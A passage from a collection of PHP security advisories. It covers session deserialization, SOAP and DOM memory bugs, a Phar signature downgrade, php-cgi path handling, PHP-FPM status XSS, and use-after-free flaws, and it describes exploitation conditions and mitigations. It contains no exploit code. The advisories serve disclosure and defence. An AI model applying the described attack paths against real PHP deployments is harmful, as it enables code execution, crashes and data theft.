The affected setup has the following conditions:

- Session upload progress is enabled, and an attacker can submit a multipart upload to a context using `php_binary` or `php_serialize` as its session serializer.
- A later or concurrent operation can access the same stored session, using the same session ID and the `php` serializer.
- For code execution, the reading application has a suitable deserialization gadget chain available.

The mismatch can arise when an application changes `session.serialize_handler` to `php` before calling `session_start()`. It can also arise between separate applications, pools, virtual hosts, or command-line processes with different fixed INI settings. With the `files` handler, this requires the same session storage directory, the same session ID, and permissions allowing both sides to access that file. Separate FPM pools do not automatically provide separate session storage. A runtime configuration change is not required, but workers using the same serializer do not create this mismatch.

During multipart processing, PHP appends the submitted `PHP_SESSION_UPLOAD_PROGRESS` value to an upload-progress session key and persists it. The `php` format separates each key from its serialized value with `|`. The other formats represent keys differently. If their output is read as `php`, an attacker-supplied delimiter can cause bytes inside the key to be passed to PHP's unserialization machinery.

Objects may be created and their deserialization or destruction callbacks invoked before trailing data causes the session decoder to reject the record. The 127-byte key limit in `php_binary` does not prevent payloads that span multiple session records.

### Impact

Successful exploitation can cause remote code execution, file modification, session corruption, or denial of service. The report includes command execution using a Guzzle object gadget on PHP 8.2.35, 8.3.36, 8.4.27, and 8.5.12. Command execution was also reproduced with a Monolog 2.11.1 gadget using a `php_serialize` writer and a `php` reader. Exploitability depends on the shared session configuration, access to the writing and reading paths, and the classes available to the reader.

An application that never changes its serializer at runtime can still be affected if another application or process writes incompatible data into the same session store.

### Affected versions

Session upload progress has been affected since it was introduced in PHP 5.4.0. The variant that uses a `php_serialize` writer requires PHP 5.5.4 or later. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. The fix disables session upload progress by default and rejects runtime changes to session settings, including `session.serialize_handler`, while upload progress is enabled. Keeping the feature disabled removes the upload-progress attack path described in this advisory. Check for existing configuration that explicitly enables it, because an explicit setting overrides the new default.

**If session upload progress is explicitly enabled in any application or pool, all readers and writers of the session data it can access must use the same `session.serialize_handler`, even after the update.** The fix does not enforce matching serializers across separate configurations.

For installations that need the feature, check the effective settings in php.ini, FPM pools, virtual hosts, application overrides, and command-line jobs. Isolate session storage when applications require different formats. When changing an existing store's format, migrate or expire its old records instead of reading them with the new serializer.

Otherwise, keep `session.upload_progress.enabled=0` in every configuration that can write to the affected session store. Set this administratively before request input is processed. Calling `ini_set()` from the application is too late. Do not rely on upload-progress cleanup to prevent a concurrent read.

## GHSA-4646-p932-gw34 — SOAP use-after-free when processing DTD entity references
- CVE: CVE-2026-129506 | Severity: medium | CVSS: None `None` | CWE: CWE-416
- Published: 2026-11-19T14:08:23Z | URL: https://github.com/php/php-src/security/advisories/GHSA-4646-p932-gw34
- Affected php/ext-soap: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-soap: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-soap: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-soap: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: NetKingJ, bukka

### Summary

PHP's SOAP extension can read freed memory while processing XML containing a document type definition (DTD) and an entity reference in an attribute value. An unauthenticated attacker who can send a crafted request to an exposed SOAP endpoint can crash the PHP process handling it. Applications that load attacker-controlled WSDL or imported schema documents can also be affected.

### Details

While cleaning up a parsed XML document, PHP frees the DTD even though attribute values can still refer to content it owns. Processing those attributes can then access freed memory. Removing the DTD also bypasses the SOAP server's normal rejection of documents containing a DTD.

The fix keeps the DTD alive for as long as the XML document needs it and restores the existing SOAP DTD check. The issue predates the changes made for [CVE-2026-91765](https://github.com/php/php-src/security/advisories/GHSA-rgrp-mwpx-f6rm) and affects earlier releases in all supported PHP branches.

### Impact

Exploitation requires the SOAP extension and an application that processes attacker-controlled SOAP XML, WSDL or schema content. Authentication does not protect an endpoint if the application parses the SOAP request before authenticating it.

A crafted document can crash the PHP worker or process, and repeated requests can disrupt service. The original report also described corrupted type information after freed memory was reused. Disclosure of sensitive process memory and arbitrary code execution have not been confirmed.

### Affected versions

SOAP server requests have been affected since PHP 5.6.0. The same cleanup has applied to WSDL and schema documents since PHP 5.0.0, but loading an untrusted WSDL or schema is not considered a security issue. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, restrict access to affected SOAP endpoints or disable them where practical. Load WSDL and imported schemas only from trusted, controlled sources.

If untrusted SOAP requests must be accepted, reject documents containing a DTD before they reach the SOAP extension. Any such filter must correctly handle the XML encodings and request-body transformations accepted by the application. A simple text search is not a complete mitigation.


## GHSA-x8r7-mg3g-74hg — Double free during DOM XML serialization
- CVE: CVE-2026-129501 | Severity: medium | CVSS: None `None` | CWE: CWE-415, CWE-416
- Published: 2026-11-19T14:08:18Z | URL: https://github.com/php/php-src/security/advisories/GHSA-x8r7-mg3g-74hg
- Affected php/ext-dom: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-dom: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: EliseZeroTwo, VincentCassiau, christos-cantina-security, ndossche, devnexen, bukka

### Summary

PHP's modern DOM XML serializer can incorrectly share ownership of a generated namespace prefix between an element and its descendant. An application that calls `saveXml()` on attacker-controlled XML or HTML can consequently use and free the same allocation more than once, which can crash the PHP process.

### Details

`Dom\XMLDocument` and `Dom\HTMLDocument` maintain a namespace-prefix map while serializing a document as XML. The serializer can generate a prefix for an attribute whose namespace has no usable prefix. Descendants initially share the ancestor's map and use copy-on-write when adding another candidate prefix for an existing namespace URI.

The vulnerable copy-on-write path duplicates the candidate list but leaves the copied pointers marked as owned. Destroying the descendant's map therefore frees a generated prefix that remains referenced by the ancestor. A later sibling can access that freed value, and destroying the ancestor's map frees the same allocation again. The fix marks generated-prefix pointers copied into descendant lists as borrowed.

Valid input can establish this state by combining namespaced attributes, nested namespace declarations and a later sibling. The input does not need to be malformed. The HTML path requires only a crafted document followed by `Dom\HTMLDocument::saveXml()`. For `Dom\XMLDocument`, the same state can arise when ordinary application code adds a namespaced attribute and the supplied document declares another prefix for that namespace.

### Impact

A remote attack requires an application to parse attacker-controlled XML or HTML using the modern DOM API and then serialize it with `saveXml()`. Applications that do not XML-serialize untrusted documents are not affected by that attack path.

The demonstrated impact is memory corruption and denial of service through a PHP process crash. Corrupting ZendMM's free list may allow later allocations in the same request to alias, but turning that into type confusion or code execution requires application-specific allocation control and has not been demonstrated through realistic application code. No confidentiality or integrity impact has been established.

Repeated requests can terminate PHP workers and reduce or exhaust an application's worker pool.

### Affected versions

The affected code was introduced in PHP 8.4.0 together with the `Dom\XMLDocument` and `Dom\HTMLDocument` classes and their XML serializer. The legacy `DOMDocument` class does not use this serializer. PHP 8.3 and earlier are not affected.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, avoid calling `saveXml()` on attacker-controlled `Dom\XMLDocument` or `Dom\HTMLDocument` instances. For HTML documents where XML output is not required, `saveHtml()` avoids the affected XML serializer. Process isolation and worker restart limits can contain individual crashes but do not remove the vulnerable behavior.


## GHSA-q23r-hr55-xmpg — SOAP information disclosure through malformed array dimensions
- CVE: CVE-2026-15353 | Severity: medium | CVSS: None `None` | CWE: CWE-125, CWE-908
- Published: 2026-11-19T14:08:10Z | URL: https://github.com/php/php-src/security/advisories/GHSA-q23r-hr55-xmpg
- Affected php/ext-soap: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-soap: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-soap: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-soap: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: ExPatch-LLC, alexandre-daubois, LukasReschke, bukka, kodareef5

### Summary

PHP's SOAP extension can expose a small amount of uninitialized heap memory when processing an encoded array with an invalid `arraySize` value. An attacker can supply a crafted SOAP request or response that causes the decoded array to contain an unexpected integer key. The value reaches the attacker if the application returns or otherwise exposes that array.

### Details

An empty, whitespace-only or non-numeric `arraySize` can describe no dimensions. PHP nevertheless reads the first array position, which has not been initialized. With PHP's default memory allocator, the read falls within a small allocated block and can return four bytes of unrelated heap data. That value is then used as an array key. When the default allocator is disabled, AddressSanitizer reports an out-of-bounds heap read.

The fix treats a size containing no dimensions as a one-dimensional array. It also covers array dimensions read from WSDL definitions. The vulnerable behaviour is present in all supported PHP branches.

### Impact

An unauthenticated client can trigger the issue through a SOAP endpoint that accepts the crafted input. A malicious or compromised SOAP server can also supply an affected response to `SoapClient`.

The demonstrated impact is limited information disclosure when the application exposes the decoded array. Simply accepting the request does not guarantee that the value is returned to the attacker. The demonstrated case does not crash or corrupt memory with PHP's default allocator. Arbitrary code execution has not been demonstrated.

### Affected versions

The affected code has been present since PHP 5.0.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, restrict access to affected SOAP endpoints and use trusted SOAP services and WSDL definitions.

Where requests or responses can be validated before they reach the SOAP extension, reject encoded arrays whose `arraySize` contains no valid dimension. Avoid returning unvalidated decoded arrays to untrusted clients. These measures reduce exposure but do not replace the parser fix.


## GHSA-68fq-fh7h-f8gr — PHAR OpenSSL signature bypass via algorithm downgrade
- CVE: CVE-2026-128090 | Severity: high | CVSS: None `None` | CWE: CWE-347, CWE-757
- Published: 2026-11-19T14:08:01Z | URL: https://github.com/php/php-src/security/advisories/GHSA-68fq-fh7h-f8gr
- Affected php/ext-phar: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-phar: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-phar: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-phar: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: iliaal, alexandre-daubois, bukka

### Summary

An attacker who can modify an OpenSSL-signed Phar archive without changing its trusted public key can make PHP accept arbitrary archive contents. The attacker changes the archive's signature type to a keyless hash such as SHA-256 and replaces the OpenSSL signature with a matching digest. Applications that execute the archive may then run attacker-controlled PHP code.

### Details

PHP stores an OpenSSL signature in the Phar archive, but obtains the verification key from a separate `<archive>.pubkey` file. For the native phar format, the archive controls the signature type through the four bytes before the `GBMB` magic. Tar- and zip-based phars control it through the first four bytes of `.phar/signature.bin`.

The verifier treats this type as authoritative when selecting the verification method. Only the OpenSSL signature types read and use `<archive>.pubkey`. MD5, SHA-1, SHA-256 and SHA-512 compare a digest that anyone can recompute. An attacker can therefore replace the archive contents and OpenSSL signature, select SHA-256 and satisfy `phar.require_hash=1` without possession of the private key. The trusted public key is not consulted.

Native, tar- and zip-based executable phars are affected. Explicitly signed tar- and zip-based `PharData` archives use the same verification path. This behaviour has been present since OpenSSL Phar signatures were introduced in PHP 5.3.0. The fix rejects a non-OpenSSL signature when an adjacent `.pubkey` file indicates that OpenSSL verification is expected. Archives without such a sidecar retain their existing signature behaviour.

### Impact

Exploitation requires the application to rely on an OpenSSL-signed Phar with a public key installed through a trusted channel, an attacker able to alter or replace the archive but not that public key, and the application subsequently loading the archive. Executing the modified archive can run attacker-controlled PHP code with the privileges of the affected process, compromising its data and availability.

The `.pubkey` file is PHP's external trust anchor and is not embedded or pinned in the Phar. If an attacker can also remove or replace it, they can already provide an archive signed with their own OpenSSL key. the fix does not protect that deployment. `phar.require_hash` alone provides corruption detection and does not authenticate keyless signatures.

### Affected versions

The affected code has been present since PHP 5.3.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Obtain the publisher's public key through an authenticated channel and install it as `<archive>.pubkey` with permissions that prevent the archive update or download path from removing or replacing it. If the key cannot be protected independently, verify the archive using another mechanism that pins a trusted key before PHP loads it.


## GHSA-5j3f-64r7-f564 — PHP-CGI out-of-bounds read and write during PATH_INFO correction
- CVE: CVE-2026-129538 | Severity: medium | CVSS: None `None` | CWE: CWE-125, CWE-787, CWE-823
- Published: 2026-11-19T14:07:53Z | URL: https://github.com/php/php-src/security/advisories/GHSA-5j3f-64r7-f564
- Affected php/sapi-cgi: vulnerable < 8.2.36 patched 8.2.36
- Affected php/sapi-cgi: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/sapi-cgi: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/sapi-cgi: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: DylanBeMe, kmm2003, iliaal, bukka, h1ei1, cx-joao-cunhadasilva

### Summary

The PHP CGI binary (`php-cgi`) can access memory outside the supplied path information when a web server passes inconsistent script and path values. Depending on the request and configuration, an unauthenticated attacker may be able to crash the PHP process, expose process memory, or corrupt memory.

This affects `php-cgi` in both CGI and FastCGI mode when `cgi.fix_pathinfo=1`, the default. PHP-FPM and PHP running as an Apache module are not affected.

### Details

The problem occurs when PHP removes a trailing path from `SCRIPT_FILENAME`, or from `PATH_TRANSLATED` in a redirected CGI request, but the supplied `PATH_INFO` is shorter than the path being removed. A present but empty `PATH_INFO` can also trigger the problem. This requires particular web server mappings; using CGI, FastCGI, or URL rewriting alone is not enough.

In `init_request_info()`, PHP calculates the replacement `PATH_INFO` by subtracting the length of the removed suffix from the end of the supplied value. If the suffix is longer, the resulting pointer lies before the `PATH_INFO` buffer. Subsequent path correction can read, write and copy memory through this invalid pointer. The fix checks the lengths before deriving the pointer and skips the rewrite when no valid replacement exists.

#### Apache CGI example

A legitimate configuration that can produce these values is a legacy Apache CGI installation using `Action`, combined with a rewrite to an absolute filesystem path. For example, this virtual-host configuration routes a short public URL to a longer route handled by an existing `/srv/site/index.php`:

```apache
DocumentRoot "/srv/site"
ScriptAlias /cgi-bin/php "/usr/local/bin/php-cgi"

AddHandler php-script .php
Action php-script /cgi-bin/php

<Directory "/srv/site">
    AcceptPathInfo On
</Directory>

RewriteEngine On
RewriteRule "^/news/(.*)$" "/srv/site/index.php/content/articles/$1" [L]
```

This fragment assumes an otherwise working Apache CGI installation with the required modules and access permissions. The `Action` arrangement is described in the [PHP CGI installation documentation](https://www.php.net/manual/en/security.cgi-bin.force-redirect.php).

A request for `/news/x` can then reach PHP with:

```text
PATH_INFO       = /news/x
PATH_TRANSLATED = /srv/site/index.php/content/articles/x
REDIRECT_URL    = /news/x
```

PHP finds the existing `index.php`, but the remaining `/content/articles/x` is longer than the original `/news/x`. Attempting to reconcile these values triggers the invalid memory access. This was reproduced through an actual HTTP request with Apache 2.4.58 and an unmodified PHP CGI binary. An `Alias` that maps `/news` to `/srv/site/index.php/content/articles` produced the same result.

The ordinary `Action` setup, a conventional rewrite to `index.php`, and a rewrite to the URL `/index.php/content/articles/x` did not trigger the issue in these tests. The vulnerable example is a valid routing configuration, but it does not imply that typical Apache PHP installations are affected.

#### Other FastCGI front ends

A front end can also expose the issue if it builds `SCRIPT_FILENAME` from an unsplit request path while supplying a shorter or empty `PATH_INFO`. Review custom FastCGI parameter mappings and configurations that forward requests without checking that the selected script exists. For nginx, this includes checking how [`fastcgi_split_path_info`](https://nginx.org/en/docs/http/ngx_http_fastcgi_module.html#fastcgi_split_path_info), `SCRIPT_FILENAME`, `PATH_INFO`, and any `try_files` check work together. A correctly split and validated script path avoids this form of the issue.

An exposed `php-cgi` FastCGI listener also allows an untrusted client to supply these parameters directly. PHP-FPM remains unaffected.

### Impact

- **Denial of service:** a single unauthenticated request can crash the `php-cgi` process handling it. Crashes were reproduced on default, non-debug builds of PHP 8.2.35, 8.3.36, 8.4.27, and 8.5.12.
- **Information disclosure:** unrelated memory can appear in `$_SERVER['PATH_INFO']` or `PATH_TRANSLATED`. This may include other request parameters or values added by the front end. Disclosure to the attacker depends on the application returning these values or making them available through logs or other output.
- **Memory corruption:** PHP can overwrite memory during path correction. Code execution has been claimed, but has not been confirmed.

### Affected versions

The out-of-bounds read has been present since PHP 4.3.0 and the out-of-bounds write since PHP 5.2.4. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a workaround, set `cgi.fix_pathinfo=0` in the configuration used by `php-cgi`, and check that the application's routing still works.

Alternatively, correct the web server mapping so that the path PHP uses identifies the existing script and any additional path information is consistent. For the Apache example above, rewriting to the URL instead of the absolute filesystem path avoided the issue:

```apache
RewriteRule "^/news/(.*)$" "/index.php/content/articles/$1" [PT,L]
```

See Apache's documentation for the [`PT` rewrite flag](https://httpd.apache.org/docs/2.4/rewrite/flags.html#flag_pt). Other rewrites and aliases can affect the result, so verify the complete configuration. Direct access to a FastCGI listener should also be restricted to trusted front ends.

## GHSA-3mg3-cr28-46gc — PHP-FPM status endpoint XSS via unescaped user and script fields
- CVE: CVE-2026-129292 | Severity: medium | CVSS: None `None` | CWE: CWE-79
- Published: 2026-11-19T14:07:47Z | URL: https://github.com/php/php-src/security/advisories/GHSA-3mg3-cr28-46gc
- Affected php/sapi-fpm: vulnerable < 8.2.36 patched 8.2.36
- Affected php/sapi-fpm: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/sapi-fpm: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/sapi-fpm: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: nicksvv, l8BL, 4n86rakam1, scadastrangelove, thesecguy45, geek-repo, August829, alimony, kloylab, bukka, arnaud-lb, rekter0, notr1ch, chongfujun, cx-joao-cunhadasilva

### Summary

PHP-FPM can include attacker-controlled request metadata without escaping it in the full status response. An unauthenticated attacker can place HTML or JavaScript in a worker's scoreboard entry and execute it in the browser of an operator who later views the full HTML status page. The attacker does not need access to the status endpoint.

### Details

The earlier fix for [CVE-2026-6735](https://github.com/php/php-src/security/advisories/GHSA-7qg2-v9fj-4mwv) escaped the request URI and query string, but left the request method, authentication user and script filename unescaped in the per-process status output. These values are stored in the PHP-FPM scoreboard and later inserted into HTML, XML and JSON responses without the encoding required by each format.

The most direct attack uses the username from an HTTP Basic authentication header. When the front end forwards this header to PHP-FPM, PHP can decode and store the supplied username even if the application does not use Basic authentication. The scoreboard retains up to 31 bytes of the username, which is enough for an HTML element with a JavaScript event handler. A request to an ordinary PHP script in the pool can therefore plant a payload that runs when another user opens the status endpoint with `full&html`. The value remains in that worker's scoreboard entry until it is replaced by a later request.

The script filename provides another injection path when an attacker can influence the filename recorded by FPM, including configurations using `cgi.fix_pathinfo=0`. Ordinary web servers restrict the characters accepted in request methods, so the request-method field does not by itself establish the same HTTP attack path. Unescaped quotes or markup in these fields can also corrupt JSON or XML status responses and interfere with monitoring consumers.

The fix applies a common, format-appropriate escaping helper to the request method, request URI, query string, authentication user and script filename before rendering the full status response. A separate client-side injection issue in the bundled `status.html` dashboard is tracked in [GHSA-q8fm-p8fx-h6r6](https://github.com/php/php-src/security/advisories/GHSA-q8fm-p8fx-h6r6).

### Impact

Exploitation requires an enabled PHP-FPM status endpoint, a request path through which attacker-controlled metadata reaches the affected pool, and a user or tool that renders the full status data as HTML. For the authentication-user attack, the front end must forward the Basic authentication header to FPM. Restricting access to the status endpoint does not prevent an attacker from planting the payload through a separate application request.

Successful exploitation runs JavaScript in the status page's origin. It can expose request URIs, query strings and other information shown on the status page. If the page shares an origin with the application, the script can also act with the viewing user's session and read data available to that origin, including cookies that are not protected by `HttpOnly`. Malformed XML or JSON can additionally disrupt status parsing and monitoring.

### Affected versions

The affected status output has been present since PHP 5.3.9. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a temporary workaround, disable the PHP-FPM status endpoint or prevent use of its full HTML output. If full status data is required, use a consumer that validates the response and treats all field values as untrusted text. Restricting status access to trusted operators remains useful, but is not a complete mitigation because those operators can receive payloads planted by other clients.


## GHSA-gr4f-wgx5-jpfv — Timezone cache use-after-free can lead to remote code execution
- CVE: CVE-2026-129496 | Severity: critical | CVSS: None `None` | CWE: CWE-416, CWE-459
- Published: 2026-11-19T14:06:44Z | URL: https://github.com/php/php-src/security/advisories/GHSA-gr4f-wgx5-jpfv
- Affected php/ext-date: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-date: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-date: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-date: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: sebastianbergmann, iluuu1994, bukka, kloylab, mbossard-wm, zeriyoshi

### Summary

PHP can retain a reference to a freed timezone cache when a diagnostic is written to a PHP error log file during process startup. A later diagnostic during early request initialization can access the freed cache before it is reset. On affected configurations, a remote attacker can trigger memory corruption, cause a worker to crash, and potentially execute arbitrary code with the privileges of the PHP worker.

### Details

PHP formats file-based error log timestamps using the configured timezone. In a non-thread-safe build, a diagnostic emitted during module startup can cause PHP to allocate the timezone cache in temporary startup memory. That memory is released at the end of startup, but the internal reference to the cache remains until the date extension initializes the first request. An earlier diagnostic, such as the warning produced when request input exceeds `max_input_vars`, can therefore read or modify a freed hash table. The released memory may already contain attacker-controlled request data.

The startup diagnostic must occur late enough that subsequent initialization does not clear the cached reference. Confirmed examples include an invalid `date.timezone` value and a warning or deprecation caused by session configuration. The diagnostic must actually be written through PHP's file-based `error_log` path. FPM's own error log does not by itself meet this condition.

In FPM and Apache mod_php, workers can inherit the stale reference from the parent process. The vulnerable window lasts until a worker completes its first normal request. Newly created or recycled workers can encounter the same condition. A crafted HTTP request has been shown to crash an FPM worker using the default `max_input_vars` value and ordinary nginx header limits. The issue has also been reproduced with CGI.

A separate local FPM proof demonstrated native command execution with known runtime addresses. It uses early HTTP Basic credential decoding to replace the stale cache, then reuses request-data allocations and triggers their destruction while `$_REQUEST` is constructed. That particular chain requires additional configuration, including `auto_globals_jit=0` and cookies in `request_order`, a suitable heap layout, and an Authorization header larger than nginx's default per-header limit. These are conditions of the demonstrated exploit, not general requirements of the underlying memory-corruption flaw. Other exploitation paths may be possible.

Native command execution has also been demonstrated in Apache mod_php. Besides the same GET/COOKIE chain, Apache has a separate path when request startup fails before the cache is reset. Request cleanup can destroy the forged cache and invoke an attacker-controlled destructor. The demonstrated variant uses a POST that exceeds a configured 2 MB PHP memory limit and requires known runtime addresses, a suitable heap layout, and a larger allowed Authorization header. It does not require cookies or changes to `auto_globals_jit` or `request_order`. ASLR remained enabled during these proofs. A remote ASLR bypass is plausible, although a complete independent bypass has not been demonstrated.

### Impact

An unauthenticated remote attacker may be able to crash PHP workers or execute arbitrary code with their privileges on an affected deployment. The trigger requires a suitable startup diagnostic, PHP error logging to a file, and an early request diagnostic in a fresh worker. Code execution has been demonstrated locally in FPM and Apache mod_php with known addresses and additional configuration assumptions. Successful exploitation does not require application-level code execution or attacker control of `PHP_VALUE` or `PHP_ADMIN_VALUE`.

### Affected versions

The affected code has been present since PHP 5.3.18 and 5.4.8. An earlier form of it was present in PHP 5.2.10, 5.2.12 to 5.2.17 and 5.3.0 to 5.3.8. This is based on code inspection.

### Mitigation

Upgrade to PHP 8.2.36, 8.3.37, 8.4.28, or 8.5.13 when the corresponding release is available. The fix formats error log timestamps in UTC outside a fully initialized active request, avoiding use of request-local timezone state at unsafe points in the lifecycle.

Until an update can be deployed, correct configuration errors and deprecated settings that produce startup diagnostics, then restart the PHP master process and all workers. Sending PHP errors to a suitable logging destination that does not use this file-timestamp path, such as syslog, also avoids the demonstrated trigger. Changing `$_REQUEST` or cookie settings is not a complete mitigation. The demonstrated Apache cleanup path does not require those settings.


## GHSA-fm2m-fjf5-v3cp — Partially overwritten session files can lead to remote code execution
- CVE: CVE-2026-126714 | Severity: critical | CVSS: None `None` | CWE: CWE-367, CWE-662
- Published: 2026-11-19T14:06:39Z | URL: https://github.com/php/php-src/security/advisories/GHSA-fm2m-fjf5-v3cp
- Affected php/ext-session: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-session: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-session: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-session: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: zplinn, iluuu1994, arnaud-lb

### Summary

PHP's file-based session handler can leave a session file containing parts of two different serialized sessions if a write is interrupted. An attacker who can influence the session contents and interrupt a replacement write may be able to make PHP deserialize attacker-controlled objects when the session is next opened. A suitable object gadget chain in the application can turn this into remote code execution.

This affects the `files` session save handler, which is PHP's default. The issue is not limited to session upload progress or PHP 8.6.

### Details

When updating a session, `ps_files_write()` writes the new serialized data into the existing file. The vulnerable implementation does not clear the existing contents before every write. If the operation stops after replacing only part of the file, the result can contain a prefix of the new session followed by a suffix of the old one. The file lock prevents competing session operations from accessing the file during the write, but does not make an interrupted write atomic.

PHP's session decoders use its unserialization machinery to restore session values. Carefully arranged old and new data can cause the combined file to be interpreted differently from either original session. Bytes that were previously part of an ordinary string can become serialized object data. A later `session_start()` or another session-reading operation can then create those objects and invoke their deserialization behavior.

Session upload progress provides one way for a remote client to influence stored session data through multipart uploads. The same underlying problem can arise when an application stores large user-controlled strings in a session. In threaded PHP builds, a hard memory-limit failure in another thread can terminate the process while the session write is in progress. This provides a way to influence where the write stops.

The fix truncates the session file to zero before writing the replacement data and aborts the write if truncation fails. An interrupted write can still lose session data, but it can no longer retain the old suffix that enables this attack.

### Impact

Successful exploitation can execute code with the privileges of the PHP worker. It requires attacker influence over the session data, an interruption at a useful point in the write, and an application with a suitable deserialization gadget chain. The issue can also corrupt session state. Authentication requirements depend on how the application exposes the affected session operations.

Other session storage implementations are not affected by this specific file-write defect, although their own handling of interrupted updates must be considered separately.

### Affected versions

The affected code has been present since PHP 4.1.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a temporary measure, disable `session.upload_progress.enabled` administratively if the feature is not needed, and limit the amount of untrusted data stored in sessions. Disabling upload progress removes that input path but does not fix applications that independently store attacker-controlled session data.

A session storage backend that replaces records atomically can avoid this file-write defect. The PHP update remains the recommended fix for applications using the built-in `files` handler.


## GHSA-8mjj-2r7p-4hg2 — Use-after-free in magic method backtraces can lead to remote code execution
- CVE: CVE-2026-129474 | Severity: critical | CVSS: None `None` | CWE: CWE-416
- Published: 2026-11-19T14:06:20Z | URL: https://github.com/php/php-src/security/advisories/GHSA-8mjj-2r7p-4hg2
- Affected php/engine: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: AdamKorcz, arnaud-lb, bukka

### Summary

PHP can access freed memory when collecting the arguments of a method handled by `__call()` or `__callStatic()` for a backtrace. On PHP 8.5 and later, an unauthenticated attacker may be able to trigger this through a crafted request that causes a fatal error while the application enters such a method. Successful exploitation can execute arbitrary code with the privileges of the PHP worker.

The demonstrated remote attack requires `fatal_error_backtraces=1` and `zend.exception_ignore_args=0`. Fatal error backtraces are enabled by default in PHP 8.5. PHP's built-in default also includes arguments, but `php.ini-production` sets `zend.exception_ignore_args=1` and prevents this attack path.

### Details

Applications and frameworks commonly use `__call()` and `__callStatic()` to forward method calls to another object, including logging facades, database interfaces and service proxies. Before PHP enters the actual magic method, it briefly represents the requested method as a separate call. A backtrace taken during this interval can collect values left behind by an earlier call instead of the current arguments. Some of those values can refer to memory that has already been freed.

The demonstrated attack submits crafted JSON to an import endpoint that processes the body and then logs it through a magic static method. The request is sized so that constructing a logging argument crosses `memory_limit`. PHP 8.5.12 introduced delayed handling of this allocation failure, allowing the fatal error to be reported while the magic method call is being entered. If fatal error backtraces include arguments, PHP can then treat request-controlled bytes in reused memory as live values. Processing or releasing the backtrace can corrupt memory or transfer control to an attacker-chosen address.

Fatal error backtraces were introduced in PHP 8.5.0. An execution time limit expiring during the same interval is another possible trigger. PHP 8.2–8.4 contain the underlying backtrace error, but reaching it requires a PCNTL signal handler or another component to inspect an interrupted call. No attacker-controlled remote trigger has been established for those branches. They are therefore outside this advisory’s affected version range.

### Impact

Remote code execution has been confirmed on PHP 8.5 and later. Exploitation depends on the application and requires control over enough request data to influence memory allocation, a reachable magic method call, and a fatal error at the relevant point. The demonstrated code execution chain also requires knowledge of usable memory addresses despite address space randomisation. Other attempts can crash the worker or produce an ordinary resource limit error.

Potentially relevant paths include [Laravel facades](https://github.com/laravel/framework/blob/v13.40.0/src/Illuminate/Support/Facades/Facade.php#L356) and [Magento guest shipping estimation](https://github.com/magento/magento2/blob/2.4.9/app/code/Magento/Quote/etc/webapi.xml#L169). These examples establish that existing applications reach magic method calls, but exploitation of a complete Laravel or Magento installation has not been demonstrated.

The presence of a framework, a magic method, or a large request body alone does not establish exploitability. The attacker does not need to upload PHP code or invoke a method name of their choosing if the application's existing request path reaches a suitable call. Authentication requirements depend on that path.

### Affected versions

The attack path was introduced in PHP 8.5.0 by fatal error backtraces, which collect the arguments of every active call whenever a fatal error is reported. PHP 8.2 to 8.4 contain the underlying backtrace error but have no known remote trigger and are outside the affected range.

### Mitigation

Upgrade to PHP 8.5.13 when it becomes available. As an immediate workaround for the fatal error attack, set `zend.exception_ignore_args=1` in the configuration used by the affected PHP workers and restart them. On PHP 8.5 and later, setting `fatal_error_backtraces=0` also prevents this attack path. Check the effective configuration, including FPM pool settings and application overrides. Changing only the CLI configuration is insufficient.

Setting `display_errors=0` does not prevent PHP from constructing the backtrace. Request-size limits and avoiding expensive processing or logging of untrusted bodies can reduce exposure, but are not a complete substitute for the configuration workaround or update. Extensions that independently inspect interrupted calls should also be reviewed.


## GHSA-mg3p-mxj9-g2mm — Incorrect RFC 3986 URI serialization for oversized input
- CVE: CVE-2026-129438 | Severity: medium | CVSS: None `None` | CWE: CWE-190, CWE-252
- Published: 2026-11-19T14:06:16Z | URL: https://github.com/php/php-src/security/advisories/GHSA-mg3p-mxj9-g2mm
- Affected php/ext-uri: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: Sahan-Chathumina-25, TimWolla, alexandre-daubois, HEXER365

### Summary

